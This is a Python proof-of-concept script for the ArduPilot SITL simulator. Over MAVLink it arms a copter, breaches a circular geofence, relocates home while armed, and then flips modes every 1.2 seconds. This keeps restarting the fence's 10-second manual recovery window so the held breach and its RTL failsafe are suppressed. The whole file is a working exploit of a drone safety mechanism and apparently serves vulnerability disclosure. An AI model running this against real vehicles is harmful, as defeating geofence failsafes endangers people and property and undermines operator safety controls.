#!/usr/bin/env python3
"""SITL PoC: repeated SET_MODE keeps AC_Fence manual recovery window alive.

Breaching the circle fence makes Copter enter RTL.  While still outside the
fence, an antenna can alternate GUIDED/LOITER faster than the 10s manual
recovery window.  Every accepted mode change calls fence.manual_recovery_start()
and restarts the window, so the held backup-fence breach is never reported.
When the mode spam stops, the held breach is released and RTL engages.
"""
import argparse, json, math, time
from pymavlink import mavutil

LAT0, LON0 = -35.363262, 149.165237
M_PER_DEG = 111320.0
COS_LAT = math.cos(math.radians(LAT0))
RADIUS_M = 60.0
BACKUP_M = RADIUS_M + 20.0
TARGET_M = 50.0


def ll_at(north_m, east_m=0.0):
    return (LAT0 + north_m / M_PER_DEG,
            LON0 + east_m / (M_PER_DEG * COS_LAT))


def dist_m(lat, lon):
    n = (lat - LAT0) * M_PER_DEG
    e = (lon - LON0) * M_PER_DEG * COS_LAT
    return math.hypot(n, e)


def drain(master, seconds, types=None):
    out, end = [], time.time() + seconds
    while time.time() < end:
        msg = master.recv_match(type=types, blocking=True, timeout=0.1)
        if msg is not None:
            out.append(msg)
    return out


def set_param(master, name, value, timeout=5.0):
    master.param_set_send(name, float(value),
                          mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
    end = time.time() + timeout
    while time.time() < end:
        msg = master.recv_match(type="PARAM_VALUE", blocking=True, timeout=0.5)
        if msg is None:
            continue
        pid = msg.param_id
        if isinstance(pid, bytes):
            pid = pid.decode("ascii", "ignore")
        if pid.rstrip("\x00") == name and abs(msg.param_value - float(value)) < 0.01:
            return True
    return False


def wait_home(master, timeout=50.0):
    end = time.time() + timeout
    while time.time() < end:
        master.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_GET_HOME_POSITION, 0,
            0, 0, 0, 0, 0, 0, 0)
        until = time.time() + 1.0
        while time.time() < until:
            msg = master.recv_match(type=["COMMAND_ACK", "HOME_POSITION"],
                                    blocking=True, timeout=0.2)
            if msg is None:
                continue
            if msg.get_type() == "COMMAND_ACK" and \
                    msg.command == mavutil.mavlink.MAV_CMD_GET_HOME_POSITION \
                    and msg.result == 0:
                return True
    return False


def wait_mode(master, want, timeout=6.0, obs=None):
    end, last = time.time() + timeout, None
    while time.time() < end:
        msg = master.recv_match(type=["HEARTBEAT", "STATUSTEXT"],
                                blocking=True, timeout=0.3)
        if msg is None:
            continue
        if msg.get_type() == "STATUSTEXT":
            if obs is not None:
                obs["statustexts"].append(msg.text)
            continue
        last = int(msg.custom_mode) & 0xFF
        if last == want:
            return True, last
    return False, last


def wait_alt(master, min_alt, timeout=25.0):
    end, alt = time.time() + timeout, None
    while time.time() < end:
        msg = master.recv_match(type=["GLOBAL_POSITION_INT", "STATUSTEXT"],
                                blocking=True, timeout=0.3)
        if msg is None:
            continue
        if msg.get_type() == "GLOBAL_POSITION_INT":
            alt = float(msg.relative_alt) / 1000.0
            if alt >= min_alt:
                return alt
    return alt

def send_target(master, north_m, alt_m):
    lat, lon = ll_at(north_m)
    master.mav.set_position_target_global_int_send(
        0, 1, 1, 6, 0x0FF8, int(lat * 1e7), int(lon * 1e7),
        float(alt_m), 0, 0, 0, 0, 0, 0, 0, 0)


def do_set_home(master, lat, lon, alt_m, obs=None, timeout=8.0):
    master.mav.command_int_send(
        1, 1, 6, mavutil.mavlink.MAV_CMD_DO_SET_HOME, 0, 0,
        0, 0, 0, 0, int(lat * 1e7), int(lon * 1e7), float(alt_m))
    end = time.time() + timeout
    while time.time() < end:
        msg = master.recv_match(type=["COMMAND_ACK", "STATUSTEXT"],
                                blocking=True, timeout=0.5)
        if msg is None:
            continue
        if msg.get_type() == "STATUSTEXT":
            if obs is not None:
                note_text(obs, msg.text)
        elif msg.command == mavutil.mavlink.MAV_CMD_DO_SET_HOME:
            return int(msg.result)
    return -1


def note_text(obs, text):
    obs["statustexts"].append(text)
    low = (text or "").lower()
    if "manual recovery started" in low:
        obs["manual_recovery_started_count"] += 1
    if "fence" in low and "breach" in low:
        obs["fence_breach_texts"].append(text)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--connection", default="tcp:127.0.0.1:5760")
    ap.add_argument("--out", default="/tmp/poc_fence_manual_recovery.json")
    ap.add_argument("--spam-seconds", type=float, default=30.0)
    args = ap.parse_args()
    obs = {
        "scenario": "fence_manual_recovery_window_reset",
        "manual_recovery_window_ms": 10000,
        "statustexts": [], "fence_breach_texts": [],
        "manual_recovery_started_count": 0,
    }
    master = mavutil.mavlink_connection(args.connection, autoreconnect=True)
    try:
        master.wait_heartbeat(timeout=30)
        master.mav.request_data_stream_send(
            1, 1, mavutil.mavlink.MAV_DATA_STREAM_ALL, 10, 1)
        params = {"FENCE_TYPE": 2, "FENCE_ACTION": 1,
                  "FENCE_RADIUS": RADIUS_M, "FENCE_ENABLE": 1,
                  "FENCE_OPTIONS": 0}
        obs["params_set"] = {
            k: set_param(master, k, v) for k, v in params.items()}
        obs["home_ready"] = wait_home(master, 50.0)
        if not obs["home_ready"]:
            raise RuntimeError("home position not ready")
        master.set_mode("GUIDED")
        ok, mode = wait_mode(master, 4, 6.0, obs)
        obs["guided_ack"] = {"ok": ok, "mode": mode}
        if not ok:
            raise RuntimeError("failed to enter GUIDED")
        armed, end = False, time.time() + 25.0
        while time.time() < end and not armed:
            master.arducopter_arm()
            until = time.time() + 1.5
            while time.time() < until:
                msg = master.recv_match(
                    type=["COMMAND_ACK", "HEARTBEAT", "STATUSTEXT"],
                    blocking=True, timeout=0.2)
                if msg is None:
                    continue
                if msg.get_type() == "STATUSTEXT":
                    note_text(obs, msg.text)
                elif msg.get_type() == "COMMAND_ACK" and msg.command == 400:
                    if msg.result == 0:
                        armed = True
                elif msg.get_type() == "HEARTBEAT":
                    if int(msg.base_mode) & 0x80:
                        armed = True
        obs["armed"] = bool(armed)
        if not armed:
            raise RuntimeError("failed to arm")
        master.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0,
            0, 0, 0, 0, 0, 0, 25.0)
        alt = wait_alt(master, 10.0, 25.0)
        obs["takeoff_alt_m"] = alt
        if alt is None or alt < 10.0:
            raise RuntimeError("takeoff failed")
        send_target(master, TARGET_M, 25.0)
        end, max_d, reached = time.time() + 30.0, 0.0, False
        while time.time() < end:
            msg = master.recv_match(
                type=["HEARTBEAT", "GLOBAL_POSITION_INT", "STATUSTEXT"],
                blocking=True, timeout=0.3)
            if msg is None:
                continue
            if msg.get_type() == "GLOBAL_POSITION_INT":
                d = dist_m(msg.lat / 1e7, msg.lon / 1e7)
                max_d = max(max_d, d)
                if d >= TARGET_M - 6.0:
                    reached = True
                    break
            elif msg.get_type() == "STATUSTEXT":
                note_text(obs, msg.text)
        obs["reached_inside_target"] = {"reached": reached,
                                        "max_dist_m": round(max_d, 1)}
        if not reached:
            raise RuntimeError("failed to fly to inside-fence target")
        # shrink the fence below the current distance: while armed and in
        # GUIDED this immediately creates a fence breach (backup fence is
        # placed 20m beyond the vehicle's current distance)
        obs["initial_radius_m"] = RADIUS_M
        obs["shrunk_radius_m"] = 40.0
        set_param(master, "FENCE_RADIUS", 40.0)
        end, mode_evt = time.time() + 20.0, None
        while time.time() < end:
            msg = master.recv_match(
                type=["HEARTBEAT", "GLOBAL_POSITION_INT", "STATUSTEXT"],
                blocking=True, timeout=0.3)
            if msg is None:
                continue
            if msg.get_type() == "STATUSTEXT":
                note_text(obs, msg.text)
            elif msg.get_type() == "HEARTBEAT":
                m = int(msg.custom_mode) & 0xFF
                if m in (6, 9):
                    mode_evt = m
                    break
        obs["initial_breach"] = {"mode": mode_evt,
                                 "max_dist_m": round(max_d, 1)}
        if mode_evt != 6:
            raise RuntimeError("initial fence RTL not observed")
        master.set_mode("GUIDED")
        ok, mode = wait_mode(master, 4, 6.0, obs)
        obs["guided_after_rtl"] = {"ok": ok, "mode": mode}
        if not ok:
            raise RuntimeError("GUIDED after fence RTL failed")
        old_home_dist = max_d
        backup_est = old_home_dist + 20.0
        # relocate home 40m south of the old home while armed.  Vehicle is
        # ~50m north of old home, so its distance from the new home is ~90m,
        # beyond the backup fence (~70m), producing a fresh breach which the
        # active manual recovery window holds back.
        new_home_lat, new_home_lon = ll_at(-40.0)
        ack = do_set_home(master, new_home_lat, new_home_lon, 0.0, obs)
        obs["home_relocation"] = {
            "ack": ack, "new_home_north_m": -40.0,
            "approx_vehicle_distance_m": round(old_home_dist + 40.0, 1),
            "backup_radius_est_m": round(backup_est, 1)}
        time.sleep(1.0)
        obs["backup_crossed"] = (ack == 0
                                 and old_home_dist + 40.0 > backup_est)
        obs["backup_radius_m"] = round(backup_est, 1)
        obs["mode_before_spam"] = mode
        if not obs["backup_crossed"]:
            raise RuntimeError("backup fence not crossed")

        supp = {"flips": 0, "failed_flips": 0,
                "uncommanded_rtl_or_land": False,
                "min_dist_m": 9999.0, "max_dist_m": 0.0, "boot_ms": []}
        supp_start = time.time()
        supp_end = supp_start + args.spam_seconds
        next_flip, current = 0.0, None
        mode_nums = {"GUIDED": 4, "BRAKE": 17}
        while time.time() < supp_end:
            if time.time() >= next_flip:
                want = "BRAKE" if current == "GUIDED" else "GUIDED"
                master.set_mode(mode_nums[want])
                got, until = False, time.time() + 1.8
                while time.time() < until:
                    msg = master.recv_match(
                        type=["HEARTBEAT", "GLOBAL_POSITION_INT",
                              "STATUSTEXT"], blocking=True, timeout=0.2)
                    if msg is None:
                        continue
                    if msg.get_type() == "GLOBAL_POSITION_INT":
                        d = dist_m(msg.lat / 1e7, msg.lon / 1e7)
                        supp["min_dist_m"] = min(supp["min_dist_m"], d)
                        supp["max_dist_m"] = max(supp["max_dist_m"], d)
                    elif msg.get_type() == "STATUSTEXT":
                        note_text(obs, msg.text)
                    elif msg.get_type() == "HEARTBEAT":
                        m = int(msg.custom_mode) & 0xFF
                        if m == mode_nums[want]:
                            got = True
                            break
                        if m in (6, 9):
                            supp["uncommanded_rtl_or_land"] = True
                            supp["uncommanded_mode"] = m
                if got:
                    supp["flips"] += 1
                    current = want
                    msg = master.recv_match(
                        type="GLOBAL_POSITION_INT", blocking=True, timeout=0.5)
                    if msg is not None:
                        supp["boot_ms"].append(int(msg.time_boot_ms))
                else:
                    supp["failed_flips"] += 1
                if supp["uncommanded_rtl_or_land"]:
                    break
                next_flip = time.time() + 1.2
            msg = master.recv_match(
                type=["HEARTBEAT", "GLOBAL_POSITION_INT", "STATUSTEXT"],
                blocking=True, timeout=0.1)
            if msg is None:
                continue
            if msg.get_type() == "GLOBAL_POSITION_INT":
                d = dist_m(msg.lat / 1e7, msg.lon / 1e7)
                supp["min_dist_m"] = min(supp["min_dist_m"], d)
                supp["max_dist_m"] = max(supp["max_dist_m"], d)
            elif msg.get_type() == "STATUSTEXT":
                note_text(obs, msg.text)
            elif msg.get_type() == "HEARTBEAT":
                m = int(msg.custom_mode) & 0xFF
                if m in (6, 9):
                    supp["uncommanded_rtl_or_land"] = True
                    supp["uncommanded_mode"] = m
                    break
        supp["elapsed_wall_s"] = round(time.time() - supp_start, 2)
        bm = supp.pop("boot_ms")
        if len(bm) >= 2:
            supp["elapsed_sim_s"] = round((bm[-1] - bm[0]) / 1000.0, 2)
            gaps = [bm[i + 1] - bm[i] for i in range(len(bm) - 1)]
            supp["max_reset_interval_sim_ms"] = max(gaps)
            supp["reset_interval_below_window"] = max(gaps) < 10000
        supp["min_dist_m"] = round(supp["min_dist_m"], 1)
        supp["max_dist_m"] = round(supp["max_dist_m"], 1)
        obs["suppression"] = supp

        ctrl = {"mode_triggered": False, "mode": None,
                "elapsed_wall_s": None}
        ctrl_start, end = time.time(), time.time() + 18.0
        while time.time() < end:
            msg = master.recv_match(
                type=["HEARTBEAT", "GLOBAL_POSITION_INT", "STATUSTEXT"],
                blocking=True, timeout=0.3)
            if msg is None:
                continue
            if msg.get_type() == "STATUSTEXT":
                note_text(obs, msg.text)
            elif msg.get_type() == "HEARTBEAT":
                m = int(msg.custom_mode) & 0xFF
                if m in (6, 9):
                    ctrl.update(mode_triggered=True, mode=m,
                                elapsed_wall_s=round(
                                    time.time() - ctrl_start, 2))
                    break
        obs["after_spam_stops"] = ctrl
        obs["success"] = bool(
            obs["initial_breach"]["mode"] == 6
            and obs["backup_crossed"]
            and supp["flips"] >= 5
            and not supp["uncommanded_rtl_or_land"]
            and supp.get("elapsed_sim_s", 0.0) >= 30.0
            and supp.get("reset_interval_below_window", False)
            and ctrl["mode_triggered"] and ctrl["mode"] in (6, 9))
    except Exception as exc:
        obs["error"], obs["success"] = str(exc), False
    finally:
        try:
            master.close()
        except Exception:
            pass
    with open(args.out, "w", encoding="utf-8") as fh:
        json.dump(obs, fh, indent=2, sort_keys=True)
    print(json.dumps(obs, sort_keys=True))
    return 0 if obs.get("success") else 1


if __name__ == "__main__":
    raise SystemExit(main())

